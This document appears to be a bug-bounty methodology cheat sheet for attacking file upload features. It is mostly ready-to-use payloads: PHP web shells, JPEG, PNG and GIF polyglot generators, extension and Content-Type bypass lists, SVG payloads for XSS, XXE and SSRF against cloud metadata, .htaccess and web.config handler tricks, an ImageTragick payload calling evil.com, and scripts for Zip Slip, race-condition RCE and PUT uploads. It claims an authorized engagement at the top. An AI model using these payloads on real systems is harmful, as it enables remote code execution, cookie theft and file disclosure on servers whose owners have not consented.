# File Upload Vulnerabilities — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Profile/Avatar Upload** — User image upload accepting arbitrary files
2. **Document Upload** — Resume, invoice, report upload endpoints
3. **Import Features** — CSV import, XML import, configuration restore
4. **Attachment Features** — Email attachment, ticket attachment, chat file sharing
5. **CMS/Editor** — Rich text editor file upload, media library
6. **API File Upload** — REST/GraphQL endpoints accepting multipart/form-data
7. **Bulk Upload** — ZIP/archive upload with server-side extraction
8. **Cloud Storage Integration** — Direct-to-S3/GCS upload with presigned URLs
9. **Webhook/Integration** — Custom integration config file upload
10. **Template Upload** — Email template, report template, theme upload
11. **Plugin/Extension** — WordPress plugin, browser extension, app module upload

## Testing Methodology

### Step 1: Identify Upload Endpoints and Constraints
Map every upload endpoint:
- What file types are accepted? (check both frontend validation and server-side)
- What is the max file size?
- Where are files stored? (same origin, CDN, S3 bucket)
- Are files served back with original extension or renamed?
- Is the Content-Type preserved or overwritten?
- Are files processed server-side? (image resize, PDF parse, ZIP extract)

### Step 2: Extension Bypass Techniques

**Double extension:**
```
shell.php.jpg
shell.php.png
shell.php.gif
shell.asp.jpg
shell.jsp.png
```

**Null byte (older systems — PHP < 5.3.4, some Java):**
```
shell.php%00.jpg
shell.php\x00.jpg
shell.php%00.png
```

**Case variation:**
```
shell.pHp
shell.PhP
shell.PHP
shell.Php
shell.pHP
shell.aSp
shell.jSp
```

**Alternative PHP extensions:**
```
shell.php3
shell.php4
shell.php5
shell.php7
shell.phtml
shell.phar
shell.phps
shell.pht
shell.pgif
shell.shtml
shell.inc
```

**Alternative ASP/ASPX extensions:**
```
shell.asp
shell.aspx
shell.asa
shell.ashx
shell.asmx
shell.cer
shell.config
```

**Alternative JSP extensions:**
```
shell.jsp
shell.jspx
shell.jsw
shell.jsv
shell.jspf
```

**Other dangerous extensions:**
```
shell.py     (Python)
shell.pl     (Perl)
shell.cgi    (CGI)
shell.sh     (Shell)
shell.bat    (Windows batch)
shell.exe    (Windows executable)
shell.dll    (Windows DLL)
shell.war    (Java WAR — Tomcat auto-deploy)
shell.jar    (Java JAR)
```

**Semicolon trick (IIS):**
```
shell.asp;.jpg
shell.aspx;.png
```

**Trailing characters:**
```
shell.php.
shell.php..
shell.php%20
shell.php%0a
shell.php%0d%0a
shell.php/
shell.php\
```

### Step 3: Content-Type Manipulation

**Change Content-Type while keeping dangerous extension:**
```
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg
```

**Change extension while keeping dangerous Content-Type:**
```
Content-Disposition: form-data; name="file"; filename="shell.jpg"
Content-Type: application/x-php
```

### Step 4: Magic Bytes / File Signature Bypass

**Prepend valid image header to PHP shell:**
```
GIF89a;<?php system($_GET['cmd']); ?>
```

**JPEG polyglot:**
```python
# Create a valid JPEG that is also PHP
with open('polyglot.php.jpg', 'wb') as f:
    # JPEG header
    f.write(b'\xFF\xD8\xFF\xE0\x00\x10JFIF')
    # PHP payload after valid JPEG header
    f.write(b'\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00')
    f.write(b'<?php system($_GET["cmd"]); ?>')
    # JPEG end marker
    f.write(b'\xFF\xD9')
```

**PNG polyglot:**
```python
with open('polyglot.php.png', 'wb') as f:
    # PNG header
    f.write(b'\x89PNG\r\n\x1a\n')
    # PHP payload in PNG comment chunk
    f.write(b'\x00\x00\x00\x1dtEXt')
    f.write(b'Comment\x00<?php system($_GET["cmd"]); ?>')
    f.write(b'\x00\x00\x00\x00')  # CRC placeholder
```

**BMP polyglot:**
```
BM<?php system($_GET['cmd']); ?>
```

### Step 5: SVG Attacks

**SVG with JavaScript (Stored XSS):**
```xml
<?xml version="1.0" standalone="no"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.cookie)">
  <circle cx="50" cy="50" r="40"/>
</svg>
```

**SVG with XXE (SSRF / File Read):**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text x="10" y="20">&xxe;</text>
</svg>
```

**SVG with SSRF:**
```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <image xlink:href="http://169.254.169.254/latest/meta-data/" width="100" height="100"/>
</svg>
```

**SVG with event handlers:**
```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <a xmlns:xlink="http://www.w3.org/1999/xlink" xlink:href="javascript:alert(1)">
    <rect width="100" height="100"/>
  </a>
</svg>
```

### Step 6: Configuration File Upload

**.htaccess upload (Apache):**
```
AddType application/x-httpd-php .evil
```
Then upload `shell.evil` with PHP code — Apache executes it as PHP.

**web.config upload (IIS):**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
  <system.webServer>
    <handlers>
      <add name="evil" path="*.evil" verb="*" 
           modules="IsapiModule" 
           scriptProcessor="C:\Windows\system32\inetsrv\asp.dll" 
           resourceType="Unspecified" />
    </handlers>
  </system.webServer>
</configuration>
```

**.user.ini upload (PHP — when .htaccess is not available):**
```
auto_prepend_file=shell.jpg
```
Upload this as `.user.ini`, then upload `shell.jpg` with PHP code.

### Step 7: ImageMagick Exploitation (ImageTragick)

**CVE-2016-3714 — delegate command injection:**
```
push graphic-context
viewbox 0 0 640 480
fill 'url(https://evil.com/image.jpg"|id > /tmp/pwned")'
pop graphic-context
```

**Save to .mvg file and upload as image.**

**CVE-2022-44268 — arbitrary file read:**
```bash
# Create PNG with injected profile pointing to target file
pngcrush -text a "profile" "/etc/passwd" input.png output.png
# Upload output.png → server processes with ImageMagick
# Download processed image → extract file contents from metadata
identify -verbose processed.png | grep -A 100 "Raw profile"
```

### Step 8: Path Traversal in Filename

**Filename manipulation in multipart upload:**
```
Content-Disposition: form-data; name="file"; filename="../../../tmp/shell.php"
Content-Disposition: form-data; name="file"; filename="..%2f..%2f..%2ftmp%2fshell.php"
Content-Disposition: form-data; name="file"; filename="....//....//....//tmp/shell.php"
```

**Overwrite existing files:**
```
Content-Disposition: form-data; name="file"; filename="../../../app/views/index.html"
(overwrite application templates with malicious content)
```

### Step 9: Race Condition in Upload

**Upload + access before validation:**
```python
import threading
import requests

def upload():
    files = {'file': ('shell.php', '<?php system("id"); ?>', 'image/jpeg')}
    requests.post('https://target.com/upload', files=files, cookies=cookies)

def access():
    for _ in range(100):
        r = requests.get('https://target.com/uploads/shell.php')
        if r.status_code == 200 and 'uid=' in r.text:
            print(f"RCE confirmed: {r.text}")
            return

# Start upload and access attempts simultaneously
t1 = threading.Thread(target=upload)
t2 = threading.Thread(target=access)
t1.start()
t2.start()
```

### Step 10: Archive Extraction Attacks (Zip Slip)

**Zip Slip — path traversal in ZIP entries:**
```python
import zipfile, io

buf = io.BytesIO()
with zipfile.ZipFile(buf, 'w') as zf:
    zf.writestr('../../../../../../app/shell.php', '<?php system($_GET["c"]); ?>')
    zf.writestr('legit.txt', 'normal file')

with open('malicious.zip', 'wb') as f:
    f.write(buf.getvalue())
```

**Symlink attack in ZIP:**
```bash
ln -s /etc/passwd evil
zip --symlinks payload.zip evil
```

**ZIP bomb (DoS):**
```python
# 42.zip — nested ZIP files expanding to petabytes
# Useful for identifying if server unpacks without limits
# Not recommended for bounty — usually out of scope
```

### Step 11: Cloud Storage Misconfigurations

**Presigned URL abuse:**
```
# If presigned URL generation doesn't validate filename:
PUT /bucket/../../etc/cron.d/evil?presigned_params...

# If presigned URL allows arbitrary Content-Type:
Upload HTML file → stored XSS on S3 bucket domain
```

**Bucket ACL after upload:**
- Check if uploaded files are publicly accessible
- Check if bucket allows listing
- Check if other users' files are accessible via predictable paths

### Step 12: PUT Method Upload

**Check if PUT upload is enabled:**
```
PUT /uploads/shell.php HTTP/1.1
Host: target.com
Content-Type: application/x-php

<?php system($_GET['cmd']); ?>
```

**WebDAV methods:**
```
MOVE /uploads/shell.txt HTTP/1.1
Destination: /uploads/shell.php
```

## Escalation Chains

**File upload → RCE:**
1. Upload web shell with extension bypass
2. Access shell at upload URL
3. Execute commands

**File upload → Stored XSS:**
1. Upload SVG with JavaScript
2. Victim views SVG → XSS fires
3. Steal cookies, session tokens

**File upload → SSRF:**
1. Upload SVG with XXE/SSRF payload
2. Server-side image processing triggers request
3. Access internal services / cloud metadata

**File upload → DoS:**
1. Upload extremely large file (bypass size limits)
2. Upload decompression bomb (ZIP, gzip)
3. Upload file triggering infinite processing loop

## References
- 10 file upload writeups catalogued from bug bounty reports
- ImageTragick (CVE-2016-3714) — ImageMagick delegate command injection
- Zip Slip (CVE-2018-1002200, Snyk research)
- CVE-2022-44268 — ImageMagick arbitrary file read via PNG metadata
- Unrestricted file upload (OWASP)
- .htaccess and .user.ini upload techniques (HackTricks)
